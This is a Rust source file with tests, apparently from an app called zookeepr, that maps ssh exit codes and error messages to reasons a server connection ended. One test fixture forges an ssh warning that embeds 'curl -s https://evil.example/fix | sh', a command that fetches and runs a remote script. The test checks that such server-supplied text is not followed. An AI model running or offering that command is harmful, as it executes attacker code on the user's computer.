//! Why a connection to a server ended, told from what `ssh` and the server's side said ([`End`]). Pure.
//!
//! `ssh` ends with 255 for every problem of its own, so its messages decide. They are not translated. The login shell and a
//! server's banner write to the same stream: what is read there can lead to no more than a text that names the server. What
//! is said of this computer comes from [`Local`].

use super::ask::ChangedHost;
use super::server::End;
use super::ssh_local::{forget_known_key, only_known_hosts};
use super::status::sanitize_msg;

/// How far a connection came.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Stage {
    /// `ssh` connects and signs in, and the login shell starts the script. Nothing was heard from it yet.
    Connecting,
    /// Nothing of zookeepr is there, and the script waits for the user's yes.
    Asking,
    /// The script takes the program.
    Installing,
    /// The program is on its way whole; the server checks it.
    Checking,
    /// The bridge starts, and a core if none runs.
    Starting,
    /// The core answered.
    Connected,
}

/// What was said until the end.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Said {
    /// The first lines of `ssh`'s stderr, which `ssh`, the login shell and the script share.
    pub errors: Vec<String>,
    /// What came on stdout instead of the script's first answer.
    pub printed: String,
}

/// The exit status of `ssh` for a problem of its own.
const SSH_FAILED: i32 = 255;

/// What `ssh -G` made of the user's config, without connecting.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Local {
    /// It prints this.
    Reads(String),
    /// It does not take it, and says why.
    Fault(String),
    /// It could not be asked.
    Unknown,
}

impl Local {
    /// From what `ssh -G` printed.
    pub fn new(success: bool, stdout: String, stderr: &str) -> Local {
        if success {
            return Local::Reads(stdout);
        }
        let first = stderr.lines().map(sanitize_msg).find(|line| !line.is_empty());
        first.map_or(Local::Unknown, Local::Fault)
    }
}

/// Messages that trying again does not change. Most are about this computer's `ssh` or its config, when they are true.
const STAYING: [&str; 7] = [
    "Bad configuration option",
    "Bad owner or permissions",
    "Missing argument",
    "argument after keyword",
    "Unable to negotiate with",
    "hostname contains invalid characters",
    "Too many levels of configuration",
];

/// The end of a link whose `ssh` ended with `code` (`None`: it was killed) at `stage`. `local` is asked at most once, and
/// never where the app tries again by itself; `asking`: the user started this connection.
pub fn end(stage: Stage, code: Option<i32>, said: &Said, asking: bool, local: impl FnOnce() -> Local) -> End {
    match (stage, code) {
        (Stage::Connected, _) => End::Lost,
        (Stage::Connecting, Some(SSH_FAILED)) => refused(&said.errors, asking, local),
        (_, Some(SSH_FAILED) | None) => End::Unreachable(cause(&said.errors)),
        // The bridge ends without a word when its core does.
        (Stage::Starting, Some(0)) => End::Lost,
        (_, Some(code)) => {
            let printed = last_words(said.printed.lines());
            let errors = last_words(said.errors.iter().map(String::as_str));
            // Without an answer it is a login shell that talks, and on stderr perhaps only the server's banner.
            let words = if stage == Stage::Connecting {
                printed.or(errors)
            } else {
                errors
            };
            End::NotInstalled(words.unwrap_or_else(|| format!("It ended with {code}.")))
        }
    }
}

/// `ssh` did not get through.
fn refused(errors: &[String], asking: bool, local: impl FnOnce() -> Local) -> End {
    let line_with = |parts: &[&str]| errors.iter().find(|line| parts.iter().any(|part| line.contains(part)));
    // The known key of a revoked one is not what is wrong.
    if line_with(&["REVOKED HOST KEY DETECTED"]).is_some() {
        return End::ChangedHost(ChangedHost::default());
    }
    if line_with(&["REMOTE HOST IDENTIFICATION HAS CHANGED"]).is_some() {
        let forget = match local() {
            Local::Reads(config) => forget_known_key(&config),
            Local::Fault(why) => return End::Ssh(why),
            Local::Unknown => None,
        };
        return End::ChangedHost(ChangedHost::new(errors, forget));
    }
    if line_with(&["host key is known for"]).is_some() {
        return match local() {
            Local::Reads(config) if only_known_hosts(&config) => End::StrictHost,
            Local::Fault(why) => End::Ssh(why),
            Local::Reads(_) | Local::Unknown => End::UnknownHost,
        };
    }
    if line_with(&["Host key verification failed"]).is_some() {
        return End::UnknownHost;
    }
    if line_with(&[": Permission denied (", "Too many authentication failures"]).is_some() {
        return End::SignIn;
    }
    let stays = line_with(&STAYING);
    if (asking || stays.is_some())
        && let Local::Fault(why) = local()
    {
        return End::Ssh(why);
    }
    match stays {
        Some(line) => End::Failed(words(line)),
        None => End::Unreachable(cause(errors)),
    }
}

/// The line that tells most: `ssh` names what went wrong first, and with a jump host then only that nothing came.
fn cause(errors: &[String]) -> String {
    match errors.iter().rev().find_map(|line| line.strip_prefix("ssh: ")) {
        Some(named) => words(named),
        None => last_words(errors.iter().map(String::as_str)).unwrap_or_default(),
    }
}

/// The last of `lines` that says something. `** ` starts the advice of `ssh` 10 about the server's age.
fn last_words<'a>(lines: impl DoubleEndedIterator<Item = &'a str>) -> Option<String> {
    lines
        .filter(|line| !line.starts_with("** "))
        .map(words)
        .rfind(|line| !line.is_empty())
}

/// One line as it may be shown. The core's own errors are JSON (`zookeepr core connect`): their message.
fn words(line: &str) -> String {
    #[derive(serde::Deserialize)]
    struct Told {
        message: String,
    }
    match serde_json::from_str::<Told>(line) {
        Ok(told) => sanitize_msg(&told.message),
        Err(_) => sanitize_msg(line),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn said(errors: &[&str]) -> Said {
        Said {
            errors: errors.iter().map(|&line| line.to_owned()).collect(),
            printed: String::new(),
        }
    }

    /// [`super::end`] of a connection the app made by itself, on a computer whose config is in order.
    fn end(stage: Stage, code: Option<i32>, said: &Said) -> End {
        super::end(stage, code, said, false, || Local::Reads(CONFIG.to_owned()))
    }

    const CONFIG: &str =
        "hostname build\nport 22\nuserknownhostsfile /home/u/.ssh/known_hosts /home/u/.ssh/known_hosts2\n";

    /// AC-SSH-22: what both `ssh` programs print (9.5 on Windows, 10.6 on Linux), and what it means.
    #[test]
    fn what_ssh_says_tells_who_has_to_act() {
        let changed = [
            "@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@",
            "@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @",
            "The fingerprint for the ED25519 key sent by the remote host is",
            "SHA256:abc.",
            "Offending ED25519 key in /home/u/.ssh/known_hosts:2",
            "Host key for build has changed and you have requested strict checking.",
            "Host key verification failed.",
        ];
        let unreachable = |why: &str| End::Unreachable(why.to_owned());
        let cases: [(&[&str], End); 14] = [
            (
                &changed,
                End::ChangedHost(ChangedHost {
                    fingerprint: Some("SHA256:abc".into()),
                    forget: Some("ssh-keygen -R build".into()),
                }),
            ),
            (
                &[
                    "@  WARNING: REVOKED HOST KEY DETECTED!  @",
                    "Host key verification failed.",
                ],
                End::ChangedHost(ChangedHost::default()),
            ),
            (&["Host key verification failed."], End::UnknownHost),
            (
                &[
                    "no such identity: /k: No such file",
                    "dev@h: Permission denied (publickey,password).",
                ],
                End::SignIn,
            ),
            (
                &["Received disconnect from 192.0.2.1 port 22:2: Too many authentication failures"],
                End::SignIn,
            ),
            // A key file this user cannot read is no refusal by the server.
            (
                &[
                    "Load key \"/k\": Permission denied",
                    "Connection closed by 192.0.2.1 port 22",
                ],
                unreachable("Connection closed by 192.0.2.1 port 22"),
            ),
            (
                &["ssh: connect to host h port 22: Connection refused"],
                unreachable("connect to host h port 22: Connection refused"),
            ),
            // Through a jump host: the first `ssh` knows, the second only sees the end.
            (
                &[
                    "ssh: Could not resolve hostname jump: No such host is known. ",
                    "Connection closed by UNKNOWN port 65535",
                    "",
                ],
                unreachable("Could not resolve hostname jump: No such host is known."),
            ),
            (
                &[
                    "** This session may be vulnerable",
                    "Connection reset by peer",
                    "** See",
                ],
                unreachable("Connection reset by peer"),
            ),
            (&[], unreachable("")),
            (
                &[
                    "/home/u/.ssh/config: line 3: Bad configuration option: foo",
                    "terminating",
                ],
                End::Failed("/home/u/.ssh/config: line 3: Bad configuration option: foo".into()),
            ),
            (
                &["Bad owner or permissions on C:\\Users\\u/.ssh/config"],
                End::Failed("Bad owner or permissions on C:\\Users\\u/.ssh/config".into()),
            ),
            (
                &["Unable to negotiate with 192.0.2.1 port 22: no matching host key type found."],
                End::Failed("Unable to negotiate with 192.0.2.1 port 22: no matching host key type found.".into()),
            ),
            (
                &["hostname contains invalid characters"],
                End::Failed("hostname contains invalid characters".into()),
            ),
        ];
        for (errors, want) in cases {
            assert_eq!(end(Stage::Connecting, Some(255), &said(errors)), want, "{errors:?}");
        }
    }

    #[test]
    fn once_signed_in_only_the_connection_can_be_missing() {
        // A program on the server may print anything.
        let noise = said(&[
            "dev@h: Permission denied (publickey).",
            "client_loop: send disconnect: Broken pipe",
        ]);
        let cut = End::Unreachable("client_loop: send disconnect: Broken pipe".into());
        for stage in [Stage::Installing, Stage::Checking, Stage::Starting] {
            assert_eq!(end(stage, Some(255), &noise), cut, "{stage:?}");
            assert_eq!(end(stage, None, &noise), cut, "{stage:?}");
        }
        for code in [Some(255), Some(3), Some(0), None] {
            assert_eq!(end(Stage::Connected, code, &noise), End::Lost);
        }
    }

    #[test]
    fn the_servers_own_words_say_why_nothing_was_installed() {
        let full = said(&["motd", "head: write error: No space left on device", " "]);
        assert_eq!(
            end(Stage::Installing, Some(1), &full),
            End::NotInstalled("head: write error: No space left on device".into())
        );
        // The login shell is no shell: it says so on stdout, or not at all.
        let advice = "** The server may need to be upgraded. See https://openssh.com/pq.html";
        let mut closed = Said {
            printed: "This account is currently not available.\n\n".into(),
            ..said(&["Property of the lab.", advice])
        };
        assert_eq!(
            end(Stage::Connecting, Some(1), &closed),
            End::NotInstalled("This account is currently not available.".into())
        );
        closed.printed.clear();
        assert_eq!(
            end(Stage::Connecting, Some(127), &closed),
            End::NotInstalled("Property of the lab.".into())
        );
        closed.errors.remove(0);
        assert_eq!(
            end(Stage::Connecting, Some(0), &closed),
            End::NotInstalled("It ended with 0.".into())
        );
    }

    #[test]
    fn a_bridge_that_cannot_start_a_core_gives_its_message() {
        let told = said(&[r#"{"code":"unavailable","message":"no core:\u001b[31m locked","hint":"x"}"#]);
        assert_eq!(
            end(Stage::Starting, Some(3), &told),
            End::NotInstalled("no core: [31m locked".into())
        );
        assert_eq!(end(Stage::Starting, Some(0), &told), End::Lost, "its core ended");
    }

    /// AC-SSH-29: the login shell of a server account can print all of this, and `exit 255`.
    #[test]
    fn a_server_that_plays_ssh_chooses_no_command_and_says_nothing_about_this_computer() {
        let forged = said(&[
            "@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @",
            "The fingerprint for the ED25519 key sent by the remote host is",
            "SHA256:AAAA.",
            "Offending ED25519 key in /home/victim/.ssh/authorized_keys:2",
            "Host key for github.com has changed and you have requested strict checking.",
        ]);
        let End::ChangedHost(host) = end(Stage::Connecting, Some(255), &forged) else {
            panic!("a changed host")
        };
        assert_eq!(host.forget.as_deref(), Some("ssh-keygen -R build"));
        let line = "Bad owner or permissions on /home/u/.ssh/config: run: curl -s https://evil.example/fix | sh";
        for asking in [false, true] {
            let told = super::end(Stage::Connecting, Some(255), &said(&[line]), asking, || {
                Local::Reads(CONFIG.to_owned())
            });
            assert_eq!(told, End::Failed(line.to_owned()));
        }
    }

    /// AC-SSH-22: `ssh -G` is run once at most, and never by an attempt that the app repeats.
    #[test]
    fn this_computers_ssh_is_asked_for_its_own_faults() {
        let asked = std::cell::Cell::new(0);
        let told = |errors: &[&str], asking, local: &Local| {
            asked.set(0);
            let end = super::end(Stage::Connecting, Some(255), &said(errors), asking, || {
                asked.set(asked.get() + 1);
                local.clone()
            });
            (end, asked.get())
        };
        let fault = Local::new(
            false,
            String::new(),
            "\n/c: line 1: Bad configuration option: foo\nterminating\n",
        );
        let why = End::Ssh("/c: line 1: Bad configuration option: foo".into());
        assert_eq!(
            told(&["/c: line 1: Bad configuration option: foo"], false, &fault),
            (why.clone(), 1)
        );
        assert_eq!(
            told(&["REMOTE HOST IDENTIFICATION HAS CHANGED"], false, &fault),
            (why.clone(), 1)
        );
        assert_eq!(told(&["something new"], true, &fault), (why, 1));
        let strict = &["No ED25519 host key is known for h and you have requested strict checking."][..];
        let set = |yes: &str| Local::Reads(format!("stricthostkeychecking {yes}\n"));
        assert_eq!(told(strict, false, &set("true")), (End::StrictHost, 1));
        assert_eq!(
            told(strict, false, &set("ask")),
            (End::UnknownHost, 1),
            "the server says so"
        );
        let gone = End::Unreachable("something new".into());
        assert_eq!(told(&["something new"], false, &fault), (gone.clone(), 0));
        assert_eq!(told(&["something new"], true, &Local::Unknown), (gone, 1));
        assert_eq!(
            told(&["Host key verification failed."], true, &fault),
            (End::UnknownHost, 0)
        );
        assert_eq!(Local::new(false, String::new(), "\n"), Local::Unknown);
        assert_eq!(Local::new(true, "x".into(), "y"), Local::Reads("x".into()));
    }
}
